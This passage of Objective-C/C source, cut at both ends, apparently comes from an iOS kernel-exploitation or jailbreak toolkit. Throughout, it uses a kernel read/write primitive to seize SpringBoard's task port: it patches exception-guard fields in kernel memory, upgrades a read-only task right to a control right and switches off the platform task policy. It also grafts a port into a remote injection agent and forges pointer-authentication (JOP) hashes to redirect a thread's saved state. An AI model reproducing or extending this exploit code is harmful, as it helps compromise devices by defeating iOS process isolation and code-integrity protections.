        !RCReadPointer(targetTro + o->thread_ro_task, &troTask,
                       &operationError, @"SpringBoard thread_ro task") ||
        !RCRead64(targetTro + o->thread_ro_exc_actions,
                  &originalActionsPointer, &operationError,
                  @"SpringBoard exception actions")) goto cleanup;
    if (troOwner != targetThread || troTask != targetTask ||
        targetPrev != targetListHead || targetCtid == 0 ||
        originalActionsPointer != 0) {
        operationError = RCError(114,
            @"SpringBoard head thread was not a clean exception target");
        goto cleanup;
    }

    guardWordAddress = targetTask + (o->task_exc_guard & ~7U);
    machInfoAddress = targetThread + o->thread_mach_exc_os_reason;
    codeAddress = targetThread + o->thread_mach_exc_code;
    astWordAddress = targetThread + (o->thread_ast & ~7U);
    if (!RCRead64(guardWordAddress, &originalGuardWord, &operationError,
                  @"task_exc_guard qword") ||
        !RCRead64(machInfoAddress, &originalMachInfo, &operationError,
                  @"thread mach_exc info") ||
        !RCRead64(codeAddress, &originalCode, &operationError,
                  @"thread mach_exc code") ||
        !RCRead64(astWordAddress, &originalASTWord, &operationError,
                  @"thread AST qword")) goto cleanup;
    unsigned guardShift = (o->task_exc_guard & 7U) * 8U;
    uint32_t guard = (uint32_t)(originalGuardWord >> guardShift);
    uint32_t deliverGuard =
        (guard & ~(TASK_EXC_GUARD_MP_CORPSE | TASK_EXC_GUARD_MP_FATAL)) |
        TASK_EXC_GUARD_MP_DELIVER;
    uint64_t guardMask = UINT64_C(0xffffffff) << guardShift;
    deliverGuardWord = (originalGuardWord & ~guardMask) |
        ((uint64_t)deliverGuard << guardShift);
    guardCode = ((uint64_t)GUARD_TYPE_MACH_PORT << 61) |
        ((uint64_t)kGUARD_EXC_INVALID_RIGHT << 32) | UINT64_C(0xf503);
    uint64_t machInfo = RCOSReasonGuard;
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    uint64_t astBit = (uint64_t)RCASTGuard << astShift;
    astWord = originalASTWord | astBit;
    if ((guard & 0xffff0000U) || (originalASTWord & astBit) ||
        machInfo <= originalMachInfo || guardCode <= originalCode) {
        operationError = RCError(115,
            @"SpringBoard guard snapshot was not safe to arm");
        goto cleanup;
    }

    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    kern_return_t kr = thread_create(mach_task_self(), &dummyMach);
    if (kr != KERN_SUCCESS || !MACH_PORT_VALID(dummyMach) ||
        !RCResolvePortKobject(selfTask, dummyMach, &dummyThread,
                              &operationError) ||
        !RCReadPointer(dummyThread + o->thread_t_tro, &dummyTro,
                       &operationError, @"task-port dummy thread_ro")) {
        if (!operationError) operationError = RCError(116,
            @"could not create task-port dummy thread");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TASK_PORT target proc=0x%016llx task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=0x%x dummy=0x%016llx",
        targetProc, targetTask, targetThread, targetTro, targetCtid,
        dummyThread);

    // All discovery and snapshots above share one relay freeze/restore. Close
    // it before the first exact write; write APIs intentionally reject an
    // open read transaction so a failure cannot silently corrupt the relay.
    if (!RCDuoWorkerIOReadSessionEnd(io, &operationError)) goto cleanup;

    guardPatched = YES;
    if (!RCWrite64(guardWordAddress, deliverGuardWord, &operationError,
                   @"task-port task_exc_guard delivery")) goto cleanup;
    guardFieldsPatched = YES;
    if (!RCWriteMonotonicMax64(machInfoAddress, machInfo,
                               &operationError,
                               @"task-port mach_exc guard type") ||
        !RCWriteMonotonicMax64(codeAddress, guardCode,
                               &operationError,
                               @"task-port mach_exc guard code")) {
        goto cleanup;
    }
    uint64_t armedGuard = 0, armedInfo = 0, armedCode = 0;
    if (!RCReadSessionBegin(&operationError,
                            @"task-port guard readback")) goto cleanup;
    BOOL armedReadback =
        RCRead64(guardWordAddress, &armedGuard, &operationError,
                 @"task-port guard readback") &&
        RCRead64(machInfoAddress, &armedInfo, &operationError,
                 @"task-port info readback") &&
        RCRead64(codeAddress, &armedCode, &operationError,
                 @"task-port code readback");
    BOOL armedSessionEnded = RCReadSessionEnd(
        &readbackEndError, @"task-port guard readback");
    if (!armedSessionEnded && !operationError)
        operationError = readbackEndError;
    if (!armedReadback || !armedSessionEnded ||
        armedGuard != deliverGuardWord || armedInfo != machInfo ||
        armedCode != guardCode ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"task-port-pre-tro")) {
        if (!operationError) operationError = RCError(117,
            @"SpringBoard guard fields did not verify");
        goto cleanup;
    }

    RCDuoTROPostWakePlan postWake = {
        .triggerAddress = astWordAddress,
        .triggerValue = astWord,
        .restoreAddress = {
            // Keep TASK_EXC_GUARD_MP_FATAL cleared until the exception reply
            // has resumed the target. Restoring it while the thread is still
            // parked makes the in-flight guard fatal and invalidates the
            // acquired thread right before handler cleanup.
            machInfoAddress, codeAddress,
        },
        .restoreValue = {
            originalMachInfo, originalCode,
        },
    };
    if (!RCSetExceptionPortWithTRODance(
            selfTask, targetTask, targetThread, targetTro, targetCtid,
            dummyMach, dummyThread, dummyTro, masks, exceptionPort,
            EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES,
            ARM_THREAD_STATE64, &postWake,
            &actionsMayBeInstalled, &dummyMutexSafe, &helperReleased,
            logger, &operationError)) goto cleanup;
    actionsMayBeInstalled = YES;
    RCLog(logger,
        @"RC DUO TASK_PORT exception_action=installed behavior=DEFAULT ast=issued");

    uint32_t exceptionTimeoutMS = MACH_PORT_VALID(registeredPort) ?
        120000 : 10000;
    if (!RCWaitDefaultException(exceptionPort, &message,
                                exceptionTimeoutMS,
                                &operationError,
                                @"target task-port EXC_GUARD")) {
        goto cleanup;
    }
    messageReceived = YES;
    BOOL validGuard = message.exception == EXC_GUARD &&
        message.codeCount >= 1 &&
        (message.code[0] == guardCode ||
         ((message.code[0] >> 61) == GUARD_TYPE_MACH_PORT &&
          (message.code[0] & UINT64_C(0xffffffff)) == UINT64_C(0xf503)));
    RCLog(logger,
        @"RC DUO TASK_PORT exception_received=1 valid_guard=%d exception=%u code=0x%016llx thread_port=0x%x task_port=0x%x",
        validGuard, message.exception,
        message.codeCount ? message.code[0] : 0,
        message.thread.name, message.task.name);
    if (!validGuard) {
        operationError = RCError(118,
            @"DEFAULT message was not the injected SpringBoard guard");
        goto cleanup;
    }

    postWakeRestored = RCDuoWorkerIOTRORestore(io, &operationError);
    if (!postWakeRestored) goto cleanup;
    guardFieldsPatched = NO;
    RCLog(logger,
        @"RC DUO TASK_PORT handler_retained=1 scope=EXC_GUARD thread_ro_untouched=1");

    // The thread descriptor delivered to an unprivileged exception server is
    // an inspect/read right on this build, so thread_suspend() cannot hold it.
    // Keep the agent parked by leaving this exception unanswered instead.
    // Upgrade the independently delivered task descriptor, perform the graft,
    // and send the one reply only after the registered port is in place.
    acquiredTask = message.task.name;
    message.task.name = MACH_PORT_NULL;
    if (!RCUpgradeTaskPortToControl(
            selfTask, targetTask, acquiredTask, &taskPortWordAddress,
            &originalTaskPortWord, &taskPortUpgraded, logger,
            &operationError)) goto cleanup;
    if (!RCDisablePlatformTaskPolicy(
            info.kernelSlide, &policyWordAddress,
            &originalPolicyWord, &taskPolicyBypassed, logger,
            &operationError)) goto cleanup;
    if (!RCLogTaskMapAccessSnapshot(
            selfTask, targetTask, logger, &operationError)) goto cleanup;
    if (!RCValidateSpringBoardTaskPort(
            acquiredTask, targetPID, requireRemoteMemory, logger,
            &operationError)) goto cleanup;
    if (taskPolicyBypassed) {
        if (!RCWrite64(policyWordAddress, originalPolicyWord,
                       &operationError, @"platform task policy restore") ||
            !RCQuiesceTransport(180000, logger, &operationError,
                                @"platform-task-policy-restore")) {
            goto cleanup;
        }
        taskPolicyBypassed = NO;
        RCLog(logger,
            @"RC DUO TASK_PORT policy_restore restored=1 address=0x%016llx original=0x%016llx",
            policyWordAddress, originalPolicyWord);
    }
    if (MACH_PORT_VALID(registeredPort)) {
        kern_return_t registerKR = mach_ports_register(
            acquiredTask, &registeredPort, 1);
        RCLog(logger,
            @"RC DVT GRAFT mach_ports_register=0x%x agent_pid=%d agent_task=0x%x checkin_port=0x%x parked=exception",
            registerKR, targetPID, acquiredTask, registeredPort);
        if (registerKR != KERN_SUCCESS) {
            operationError = RCError(132, [NSString stringWithFormat:
                @"agent check-in port registration failed: 0x%x",
                registerKR]);
            goto cleanup;
        }
        registeredPortGrafted = YES;
    }
    if (!RCReplyDefaultException(&message, KERN_SUCCESS, &operationError,
                                 @"target task-port graft commit")) {
        goto cleanup;
    }
    messageReplied = YES;
    RCLog(logger,
        @"RC DVT GRAFT exception_commit=0x0 agent_pid=%d parked=0",
        targetPID);
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError,
                   @"task-port post-reply guard restore") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"task-port-post-reply-guard")) {
        goto cleanup;
    }
    guardPatched = NO;
    if (!RCRetainExceptionPort(exceptionPort)) {
        operationError = RCError(131,
            @"retained exception-port capacity changed during acquisition");
        goto cleanup;
    }
    exceptionPort = MACH_PORT_NULL;
    actionsMayBeInstalled = NO;
    verified = YES;
    if (taskPort) *taskPort = acquiredTask;
    acquiredTask = MACH_PORT_NULL;
    success = YES;
    // Commit the type upgrade for the lifetime of the returned send right.
    // The receive right and signed ip_kobject were never changed.
    taskPortUpgraded = NO;
    RCLog(logger,
        @"RC DUO TASK_PORT result=PASS pid=%d task_port=0x%x handler_retained=1 fields_restored=1 quarantined=0",
        targetPID, taskPort ? *taskPort : MACH_PORT_NULL);

cleanup:
    if (io && io->readSessionActive) {
        NSError *sessionError = nil;
        if (!RCDuoWorkerIOReadSessionEnd(io, &sessionError) &&
            !operationError) {
            operationError = sessionError;
        }
    }
    if (io->postWakeScriptSequence && !postWakeRestored) {
        NSError *restoreError = nil;
        if (RCDuoWorkerIOTRORestore(io, &restoreError)) {
            postWakeRestored = YES;
            guardPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    // On a failed graft, remove the disposable agent's registered port while
    // its upgraded task right is still usable.  A one-entry null set clears
    // the slot that this transaction installed.
    if (!success && registeredPortGrafted &&
        MACH_PORT_VALID(acquiredTask)) {
        mach_port_t emptyRegisteredPort = MACH_PORT_NULL;
        kern_return_t resetKR = mach_ports_register(
            acquiredTask, &emptyRegisteredPort, 1);
        RCLog(logger,
            @"RC DVT GRAFT cleanup_ports_register=0x%x agent_pid=%d",
            resetKR, targetPID);
        if (resetKR == KERN_SUCCESS) {
            registeredPortGrafted = NO;
        } else if (!operationError) {
            operationError = RCError(133, [NSString stringWithFormat:
                @"agent check-in port rollback failed: 0x%x", resetKR]);
        }
    }

    // Clear the temporary per-thread action before rolling the acquired task
    // descriptor back to inspect/read.  The delivered thread descriptor is
    // not a control right, but task_threads() through acquiredTask is.
    if (actionsMayBeInstalled && messageReceived &&
        MACH_PORT_VALID(message.thread.name)) {
        kern_return_t clearKR = thread_set_exception_ports(
            message.thread.name, masks, MACH_PORT_NULL,
            EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES,
            THREAD_STATE_NONE);
        mach_port_t clearTask = MACH_PORT_VALID(acquiredTask) ?
            acquiredTask : message.task.name;
        if (clearKR != KERN_SUCCESS && MACH_PORT_VALID(clearTask)) {
            clearKR = RCClearThreadHandlerThroughTask(
                clearTask, targetCtid, masks, logger);
        }
        if (clearKR == KERN_SUCCESS) {
            handlerCleared = YES;
            actionsMayBeInstalled = NO;
        }
    }
    if (messageReceived && !messageReplied) {
        NSError *replyError = nil;
        if (RCReplyDefaultException(&message, KERN_SUCCESS, &replyError,
                                    @"SpringBoard task-port cleanup resume")) {
            messageReplied = YES;
        } else if (!operationError) {
            operationError = replyError;
        }
    }

    // The original guard policy may make an in-flight guard fatal.  Restore
    // it only after the exception reply has released the target thread.
    if ((guardPatched || guardFieldsPatched) && io->fd >= 0 &&
        (!messageReceived || messageReplied)) {
        BOOL restored = YES;
        if (guardFieldsPatched) {
            restored = RCWrite64(machInfoAddress, originalMachInfo, NULL,
                                 @"task-port cleanup mach info") &&
                RCWrite64(codeAddress, originalCode, NULL,
                          @"task-port cleanup code") && restored;
        }
        if (guardPatched) {
            restored = RCWrite64(guardWordAddress, originalGuardWord, NULL,
                                 @"task-port cleanup guard") && restored;
        }
        if (restored && RCQuiesceTransport(
                180000, logger, NULL, @"task-port-cleanup-fields")) {
            guardPatched = NO;
            guardFieldsPatched = NO;
        }
    }
    if (taskPolicyBypassed && policyWordAddress && io->fd >= 0) {
        NSError *restoreError = nil;
        BOOL restored = RCWrite64(
            policyWordAddress, originalPolicyWord, &restoreError,
            @"platform task policy rollback") &&
            RCQuiesceTransport(180000, logger, &restoreError,
                               @"platform-task-policy-rollback");
        RCLog(logger,
            @"RC DUO TASK_PORT policy_rollback restored=%d address=0x%016llx original=0x%016llx",
            restored, policyWordAddress, originalPolicyWord);
        if (restored) {
            taskPolicyBypassed = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    if (taskPortUpgraded && taskPortWordAddress && io->fd >= 0) {
        NSError *restoreError = nil;
        BOOL restored = RCWrite64(
            taskPortWordAddress, originalTaskPortWord, &restoreError,
            @"task-port type rollback") &&
            RCQuiesceTransport(180000, logger, &restoreError,
                               @"task-port-type-rollback");
        RCLog(logger,
            @"RC DUO TASK_PORT type_rollback restored=%d address=0x%016llx original=0x%016llx",
            restored, taskPortWordAddress, originalTaskPortWord);
        if (restored) {
            taskPortUpgraded = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    BOOL quarantined = !dummyMutexSafe || guardPatched ||
        guardFieldsPatched || io->postWakeScriptSequence ||
        taskPortUpgraded || taskPolicyBypassed ||
        (!success && registeredPortGrafted) ||
        (actionsMayBeInstalled && !handlerCleared) ||
        (messageReceived && !messageReplied);
    if (quarantined) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
            @"RC DUO TASK_PORT quarantined=1 mutex_safe=%d fields=%d post_wake=%u handler=%d replied=%d reboot_required=1",
            dummyMutexSafe, guardPatched || guardFieldsPatched,
            io->postWakeScriptSequence, handlerCleared, messageReplied);
        if (error) *error = operationError ?: RCError(120,
            @"task-port acquisition could not be safely unwound");
        return NO;
    }
    RCReleaseDefaultExceptionRights(&message);
    if (MACH_PORT_VALID(acquiredTask))
        mach_port_deallocate(mach_task_self(), acquiredTask);
    if (MACH_PORT_VALID(dummyMach)) {
        thread_terminate(dummyMach);
        mach_port_deallocate(mach_task_self(), dummyMach);
    }
    if (MACH_PORT_VALID(exceptionPort)) RCDestroyPort(exceptionPort);
    if (attached) krw_duo_detach_worker_io();
    if (!success) {
        RCLog(logger,
            @"RC DUO TASK_PORT result=FAIL verified=%d helper_released=%d error=%@",
            verified, helperReleased,
            operationError.localizedDescription ?: @"unknown");
        if (error) *error = operationError ?: RCError(121,
            @"SpringBoard task-port acquisition failed");
    }
    return success;
}

BOOL krw_duo_acquire_springboard_task_port(
    RCDuoWorkerIO *io, const _Atomic BOOL *expired, pid_t targetPID,
    mach_port_t *taskPort, krw_log_block_t logger, NSError **error) {
    return RCAcquireTargetTaskPort(
        io, expired, targetPID, "SpringBoard", MACH_PORT_NULL,
        taskPort, YES, logger, error);
}

BOOL krw_duo_acquire_springboard_task_port_for_platform_helper(
    RCDuoWorkerIO *io, const _Atomic BOOL *expired, pid_t targetPID,
    mach_port_t *taskPort, krw_log_block_t logger, NSError **error) {
    return RCAcquireTargetTaskPort(
        io, expired, targetPID, "SpringBoard", MACH_PORT_NULL,
        taskPort, NO, logger, error);
}

BOOL krw_duo_prepare_remote_injection_agent(
    RCDuoWorkerIO *io, const _Atomic BOOL *expired, pid_t agentPID,
    mach_port_t checkinPort, mach_port_t *taskPort,
    krw_log_block_t logger, NSError **error) {
    if (!MACH_PORT_VALID(checkinPort)) {
        if (taskPort) *taskPort = MACH_PORT_NULL;
        if (error) *error = RCError(134,
            @"RemoteInjectionAgent graft requires a valid DTX check-in port");
        return NO;
    }
    return RCAcquireTargetTaskPort(
        io, expired, agentPID, "RemoteInjectionA", checkinPort,
        taskPort, NO, logger, error);
}

typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
} RCDuoOwnedSavedStateContext;

__attribute__((naked, noinline))
static void RCDuoOwnedSavedStateTrap(void) {
    __asm__ volatile(
        "mov x9, #0x401\n"
        "ldr x9, [x9]\n"
        "brk #0\n");
}

__attribute__((noinline, noreturn))
static void RCDuoOwnedSavedStateLanding(void *rawContext) {
    RCDuoOwnedSavedStateContext *context = rawContext;
    atomic_store_explicit(&context->phase, 3, memory_order_release);
    pthread_exit(NULL);
    __builtin_unreachable();
}

static void *RCDuoOwnedSavedStateThread(void *rawContext) {
    RCDuoOwnedSavedStateContext *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    while (atomic_load_explicit(&context->phase,
                                memory_order_acquire) < 2) {
        usleep(500);
    }
    RCDuoOwnedSavedStateTrap();
    atomic_store_explicit(&context->phase, -1, memory_order_release);
    return NULL;
}

BOOL krw_duo_owned_saved_state_probe(RCDuoWorkerIO *io,
                                     const _Atomic BOOL *expired,
                                     krw_log_block_t logger,
                                     NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(97,
            @"owned saved-state proof requires exact Duo KRW");
        return NO;
    }
    gRCDuoWorkerIOQuarantined = NO;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoOwnedSavedStateContext context = {0};
    RCDuoDefaultExceptionMessage message = {0};
    RCDuoThreadState originalState = {0};
    RCDuoSavedStateHead savedHead = {0};
    RCDuoSavedStateTail savedTail = {0};
    RCDuoPACSigner jopSigner;
    RCInitializePACSigner(&jopSigner);
    uint64_t selfProc = 0, selfTask = 0, kernelThread = 0;
    uint64_t savedStateAddress = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t savedX16 = 0, savedX17 = 0, savedJOPHash = 0;
    uint64_t computedOriginalHash = 0, computedRedirectedHash = 0;
    pthread_t pthread = NULL;
    mach_port_t targetMach = MACH_PORT_NULL;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    BOOL attached = NO, messageReceived = NO, replied = NO;
    BOOL writeIssued = NO, quiesced = NO, landed = NO;
    BOOL stateMatched = NO;

    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    if (!RCDuoWorkerIOConnect(io, expired, &operationError) ||
        !krw_duo_attach_worker_io(io, &operationError)) goto cleanup;
    attached = YES;
    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    int createResult = pthread_create(&pthread, NULL,
        RCDuoOwnedSavedStateThread, &context);
    if (createResult != 0 || !pthread) {
        operationError = RCError(98, [NSString stringWithFormat:
            @"owned saved-state pthread_create failed: %d", createResult]);
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 500 &&
         atomic_load_explicit(&context.phase, memory_order_acquire) < 1;
         ++tick) usleep(10000);
    targetMach = (mach_port_t)atomic_load_explicit(
        &context.threadPort, memory_order_acquire);
    if (!MACH_PORT_VALID(targetMach) ||
        !RCResolvePortKobject(selfTask, targetMach, &kernelThread,
                              &operationError) ||
        !RCRead64(kernelThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"owned saved-state ROP key") ||
        !RCRead64(kernelThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"owned saved-state JOP key") ||
        !RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &jopSigner, &operationError)) goto cleanup;
    kern_return_t kr = thread_set_exception_ports(
        targetMach, EXC_MASK_BAD_ACCESS, exceptionPort,
        EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(99, [NSString stringWithFormat:
            @"owned DEFAULT exception install failed: 0x%x", kr]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SAVED_STATE prepared=1 thread=0x%016llx behavior=DEFAULT",
        kernelThread);
    atomic_store_explicit(&context.phase, 2, memory_order_release);
    if (!RCWaitDefaultException(exceptionPort, &message, 5000,
                                &operationError,
                                @"owned saved-state trap")) goto cleanup;
    messageReceived = YES;
    BOOL validTrap = message.exception == EXC_BAD_ACCESS &&
        message.codeCount >= 2 && message.code[1] == UINT64_C(0x401);
    if (!validTrap) {
        operationError = RCError(100, [NSString stringWithFormat:
            @"owned trap mismatch exception=%u code0=0x%016llx code1=0x%016llx",
            message.exception,
            message.codeCount ? message.code[0] : 0,
            message.codeCount >= 2 ? message.code[1] : 0]);
        goto cleanup;
    }
    mach_msg_type_number_t stateCount = ARM_THREAD_STATE64_COUNT;
    kr = thread_get_state(message.thread.name, ARM_THREAD_STATE64,
        (thread_state_t)&originalState, &stateCount);
    if (kr != KERN_SUCCESS || stateCount != ARM_THREAD_STATE64_COUNT) {
        operationError = RCError(101, [NSString stringWithFormat:
            @"owned trapped thread_get_state failed: 0x%x count=%u",
            kr, stateCount]);
        goto cleanup;
    }
    if (!RCReadSavedStateSparse(kernelThread, &savedStateAddress,
                                &savedHead, &savedTail,
                                &operationError,
                                @"owned ARM_SAVED_STATE64")) {
        goto cleanup;
    }
    if (!RCRead64(savedStateAddress +
                      offsetof(RCDuoSavedState64, x[16]),
                  &savedX16, &operationError,
                  @"owned ARM_SAVED_STATE64 x16") ||
        !RCRead64(savedStateAddress +
                      offsetof(RCDuoSavedState64, x[17]),
                  &savedX17, &operationError,
                  @"owned ARM_SAVED_STATE64 x17") ||
        !RCRead64(savedStateAddress +
                      offsetof(RCDuoSavedState64, jophash),
                  &savedJOPHash, &operationError,
                  @"owned ARM_SAVED_STATE64 jophash")) {
        goto cleanup;
    }
    stateMatched = RCSparseSavedStateMatchesThreadState(
        &savedHead, &savedTail, &originalState);
    if (!stateMatched) {
        RCLog(logger,
            @"RC DUO SAVED_STATE sparse_mismatch saved_x0=0x%016llx mach_x0=0x%016llx saved_x28=0x%016llx mach_x28=0x%016llx saved_fp=0x%016llx mach_fp=0x%016llx saved_lr=0x%016llx mach_lr=0x%016llx saved_sp=0x%016llx mach_sp=0x%016llx saved_pc=0x%016llx mach_pc=0x%016llx saved_cpsr=0x%08x mach_cpsr=0x%08x",
            savedHead.x0, originalState.x[0],
            savedTail.x28, originalState.x[28],
            savedTail.fp, originalState.fp,
            savedTail.lr, originalState.lr,
            savedTail.sp, originalState.sp,
            savedTail.pc, originalState.pc,
            savedTail.cpsr, originalState.cpsr);
        operationError = RCError(102,
            @"owned internal saved state did not match Mach thread state");
        goto cleanup;
    }
    RCDuoThreadState redirectedState = originalState;
    arm_thread_state64_t signedState = {0};
    memcpy(&signedState, &redirectedState, sizeof(redirectedState));
    void (*landingFptr)(void) =
        (void (*)(void))RCDuoOwnedSavedStateLanding;
    arm_thread_state64_set_pc_fptr(signedState, landingFptr);
    memcpy(&redirectedState, &signedState, sizeof(redirectedState));
    redirectedState.x[0] = (uint64_t)(uintptr_t)&context;
    uint64_t redirectedPC = redirectedState.pc & kDuoUserVAMask;
    RCDuoJOPHashInputs originalHashInputs = {
        .savedState = savedStateAddress,
        .pc = savedTail.pc,
        .cpsr = savedTail.cpsr,
        .lr = savedTail.lr,
        .x16 = savedX16,
        .x17 = savedX17,
    };
    RCDuoJOPHashInputs redirectedHashInputs = originalHashInputs;
    redirectedHashInputs.pc = redirectedPC;
    uint64_t signedCanaryFirst = 0, signedCanarySecond = 0;
    if (!RCComputePACAndJOPHashes(
            &jopSigner,
            UINT64_C(0x401), UINT64_C(0x7481000000000000),
            UINT64_C(0x501), UINT64_C(0x77d3000000000000),
            &originalHashInputs, &redirectedHashInputs,
            &signedCanaryFirst, &signedCanarySecond,
            &computedOriginalHash, &computedRedirectedHash,
            &operationError)) goto cleanup;
    BOOL hashMatched = computedOriginalHash == savedJOPHash;
    RCLog(logger,
        @"RC DUO SAVED_STATE hash_preflight=%d saved=0x%016llx computed=0x%016llx redirected=0x%016llx state=0x%016llx pc=0x%016llx lr=0x%016llx x16=0x%016llx x17=0x%016llx",
        hashMatched, savedJOPHash, computedOriginalHash,
        computedRedirectedHash, savedStateAddress, savedTail.pc,
        savedTail.lr, savedX16, savedX17);
    if (!hashMatched) {
        operationError = RCError(108,
            @"cooperative PACGA oracle did not reproduce the kernel JOP hash");
        goto cleanup;
    }
    writeIssued = YES;
    if (!RCWriteSavedStateWord(
            savedStateAddress + offsetof(RCDuoSavedState64, x[0]),
            redirectedState.x[0], &operationError,
            @"owned ARM_SAVED_STATE64 x0 redirect") ||
        !RCWriteSavedStateWord(
            savedStateAddress + offsetof(RCDuoSavedState64, pc),
            redirectedPC, &operationError,
            @"owned ARM_SAVED_STATE64 pc redirect") ||
        !RCWriteSavedStateWord(
            savedStateAddress + offsetof(RCDuoSavedState64, jophash),
            computedRedirectedHash, &operationError,
            @"owned ARM_SAVED_STATE64 jophash redirect") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"owned-saved-state")) goto cleanup;
    quiesced = YES;
    RCLog(logger,
        @"RC DUO SAVED_STATE patched=1 address=0x%016llx pc=0x%016llx x0=0x%016llx jophash=0x%016llx",
        savedStateAddress, redirectedPC, redirectedState.x[0],
        computedRedirectedHash);
    if (!RCReplyDefaultException(&message, KERN_SUCCESS, &operationError,
                                 @"owned saved-state resume")) goto cleanup;
    replied = YES;
    RCReleaseDefaultExceptionRights(&message);
    for (unsigned tick = 0; tick < 500; ++tick) {
        if (atomic_load_explicit(&context.phase,
                                 memory_order_acquire) == 3) {
            landed = YES;
            break;
        }
        usleep(10000);
    }
    if (!landed) operationError = RCError(103,
        @"owned saved-state redirect did not reach its landing function");

cleanup:
    if (writeIssued && !quiesced) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
            @"RC DUO SAVED_STATE quarantined=1 reason=write-not-quiesced reboot_required=1");
        if (error) *error = operationError ?: RCError(104,
            @"saved-state write could not be quiesced");
        return NO;
    }
    if (messageReceived && !replied && MACH_PORT_VALID(targetMach))
        thread_terminate(targetMach);
    RCReleaseDefaultExceptionRights(&message);
    if (landed && pthread) pthread_join(pthread, NULL);
    else if (MACH_PORT_VALID(targetMach)) thread_terminate(targetMach);
    if (MACH_PORT_VALID(jopSigner.thread) || jopSigner.cooperativeCreated)
        RCDestroyPACSigner(&jopSigner);
    if (attached) krw_duo_detach_worker_io();
    if (MACH_PORT_VALID(targetMach))
        mach_port_deallocate(mach_task_self(), targetMach);
    if (MACH_PORT_VALID(exceptionPort)) RCDestroyPort(exceptionPort);
    RCLog(logger,
        @"RC DUO SAVED_STATE pass=%d trapped=%d matched=%d quiesced=%d landed=%d",
        landed && quiesced, messageReceived,
        stateMatched, quiesced, landed);
    if (!(landed && quiesced) && error)
        *error = operationError ?: RCError(105,
            @"owned saved-state proof did not complete");
    return landed && quiesced;
}

static BOOL RCPrepareCooperativePACSigner(uint64_t selfTask,
                                          uint64_t ropKey, uint64_t jopKey,
                                          RCDuoPACSigner *signer,
                                          NSError **error);
static BOOL RCExecuteCooperativePACSigner(RCDuoPACSigner *signer,
                                           uint64_t first,
                                           uint64_t firstModifier,
                                           uint64_t second,
                                           uint64_t secondModifier,
                                           uint64_t *signedFirst,
                                           uint64_t *signedSecond,
                                           NSError **error);
static BOOL RCExecuteCooperativePACSignerWithJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error);

static void RCInitializePACSigner(RCDuoPACSigner *signer) {
    memset(signer, 0, sizeof(*signer));
    signer->thread = MACH_PORT_NULL;
    signer->exceptionPort = MACH_PORT_NULL;
}

static void RCDestroyPACSigner(RCDuoPACSigner *signer) {
    if (MACH_PORT_VALID(signer->thread)) {
        kern_return_t kr = thread_terminate(signer->thread);
        if (kr != KERN_SUCCESS) {
            fprintf(stderr,
                "RC DUO PAC cleanup quarantined=1 thread_terminate=0x%x\n",
                kr);
            return;
        }
        mach_port_deallocate(mach_task_self(), signer->thread);
    } else if (signer->cooperativeCreated) {
        fprintf(stderr,
            "RC DUO PAC cleanup quarantined=1 unpublished_thread=1\n");
        return;
    }
    RCDestroyPort(signer->exceptionPort);
    free(signer->stack);
    free(signer->cooperative);
    RCInitializePACSigner(signer);
}

/*
 * Prepare a fresh one-shot signer while the target is still running.  The
 * expensive kernel reads, PAC-key transplant, and key readbacks must all
 * happen before SpringBoard is parked.  TH_IN_MACH_EXCEPTION deliberately
 * remains set on the suspended helper so the one post-trap thread_set_state
 * call is Mach-only; RCExecutePACSigner restores the original option before
 * the helper is resumed.
 */
static BOOL RCPreparePACSigner(uint64_t selfTask,
                               uint64_t ropKey, uint64_t jopKey,
                               RCDuoPACSigner *signer, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    RCInitializePACSigner(signer);
    if (![NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-pac-signer-suspended-legacy"])
        return RCPrepareCooperativePACSigner(
            selfTask, ropKey, jopKey, signer, error);
    kern_return_t kr = thread_create(mach_task_self(), &signer->thread);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(34, @"PAC helper thread_create failed");
        return NO;
    }
    if (!RCResolvePortKobject(selfTask, signer->thread,
                              &signer->kernelThread, error)) {
        return NO;
    }
